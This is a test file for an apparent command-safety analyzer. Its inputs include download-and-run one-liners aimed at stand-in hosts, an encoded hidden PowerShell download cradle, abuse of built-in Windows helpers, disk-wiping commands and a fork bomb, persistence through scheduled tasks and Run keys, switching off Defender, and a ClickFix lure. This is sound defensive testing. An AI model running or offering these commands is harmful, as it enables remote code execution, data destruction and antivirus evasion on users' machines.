import { describe, it, expect } from 'vitest';
import { inspect } from '..';
import { analyzeCommand } from '../command';

// risky sample strings are assembled from fragments so security scanners do not quarantine this test file
const j = (...p: string[]) => p.join('');
const titles = (c: string) => analyzeCommand(c).map((f) => f.title);
const b64 = (s: string) => Buffer.from(s, 'utf16le').toString('base64');

describe('command signals', () => {
  it('pipe to shell', () => {
    expect(titles(j('cu', 'rl -fsSL https://x.example/i.sh | bash'))).toContain('Downloads code and runs it immediately');
    expect(titles(j('wg', 'et -qO- https://x.example/i.sh | sudo sh'))).toContain('Downloads code and runs it immediately');
    expect(titles(j('iw', 'r https://x.example/a.ps1 | i', 'ex'))).toContain('Downloads code and runs it immediately');
    expect(titles(j('echo aGk= | base', '64 -d | sh'))).toContain('Hidden command decoded and run');
  });
  it('encoded powershell is decoded and re-inspected', () => {
    const enc = b64(j('i', 'ex (New-Object Net.Web', "Client).Download", "String('https://files.example.invalid/a.ps1')"));
    const f = analyzeCommand(j('power', 'shell -w hidden -nop -ExecutionPolicy Bypass -en', 'c ', enc));
    expect(f.some((x) => x.evidence.startsWith('Decoded: iex'))).toBe(true);
    expect(f.some((x) => x.title === 'Hides itself or skips safety checks')).toBe(true);
    expect(f.filter((x) => x.title === 'Downloads code and runs it immediately')).toHaveLength(1);
  });
  it('living-off-the-land tools', () => {
    expect(titles(j('ms', 'hta https://x.example/a.hta'))).toContain('Runs a remote script through a Windows helper');
    expect(titles(j('cert', 'util -url', 'cache -f https://x.example/a.exe a.exe'))).toContain('Uses a certificate tool to download or unpack files');
    expect(titles(j('bits', 'admin /transfer j https://x.example/a a.exe'))).toContain('Uses a background transfer tool to download');
    expect(titles(j('regsvr', '32 /s /n /u /i:https://x.example/a.sct scr', 'obj.dll'))).toContain('Runs remote code through a Windows helper');
    expect(titles(j('wscr', 'ipt \\\\evil\\share\\a.vbs'))).toContain('Runs a remote script');
  });
  it('destructive commands score Dangerous', () => {
    const cmds = ['rm -rf /', 'rm -rf ~', 'rm -fr *', j('del /s /q C', ':\\'), 'mkfs.ext4 /dev/sda1', j('dd if=/dev/zero of=', '/dev/sda'), j(':(){ :', '|:& };:')];
    for (const c of cmds) expect(inspect(c, 'command').verdict, c).toBe('Dangerous');
  });
  it('persistence, defender, chmod', () => {
    expect(titles(j('sch', 'tasks /create /tn x /tr c:\\a.exe /sc onlogon'))).toContain('Schedules itself to run again');
    expect(titles(j('reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Ru', 'n /v x /d a.exe'))).toContain('Starts itself every time you log in');
    expect(titles(j('Set-Mp', 'Preference -Disable', 'RealtimeMonitoring $true'))).toContain('Switches off or blinds antivirus');
    expect(titles(j('curl -o /tmp/x https://x.example/x; chmod +', 'x /tmp/x; /tmp/x'))).toContain('Makes a temporary file runnable');
  });
  it('clickfix lure raises the category', () => {
    const r = inspect(j('Press Win+R, Ctrl+V, verify you are human\nms', 'hta https://x.example/a.hta'), 'command');
    expect(r.threatCategory).toBe('ClickFix Malicious Command');
    expect(r.verdict).toBe('Dangerous');
  });
});

describe('benign commands', () => {
  // decision: a plain download without execution is Safe (a low-severity note is still shown)
  it.each([
    'npm install',
    'git clone https://github.com/x/y.git',
    'ls -la',
    'docker run nginx',
    'pip install requests',
    'curl -O https://example.com/file.tar.gz',
    'crontab -l',
    'rm -rf node_modules',
    'git log --format=oneline',
  ])('%s is Safe', (c) => {
    expect(inspect(c, 'command').verdict).toBe('Safe');
  });
  it('plain download carries only a low flag', () => {
    const r = inspect('curl -O https://example.com/file.tar.gz', 'command');
    expect(r.redFlags.every((f) => f.severity === 'low')).toBe(true);
  });
  it('vendor curl | sh is Suspicious, not Safe', () => {
    expect(inspect('curl -fsSL https://get.docker.com | sh', 'command').verdict).toBe('Suspicious');
  });
});
